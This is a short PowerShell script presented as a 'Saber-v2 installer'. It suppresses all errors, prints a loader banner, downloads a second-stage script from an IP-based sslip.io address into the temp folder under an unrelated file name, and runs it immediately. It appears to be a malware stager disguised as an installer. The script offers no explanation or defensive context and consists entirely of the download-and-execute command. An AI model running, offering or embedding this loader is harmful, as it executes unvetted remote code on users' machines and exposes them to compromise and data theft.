# Saber-v2 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Saber-v2 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Saber-v2.ps1' -OutFile $p
& $p
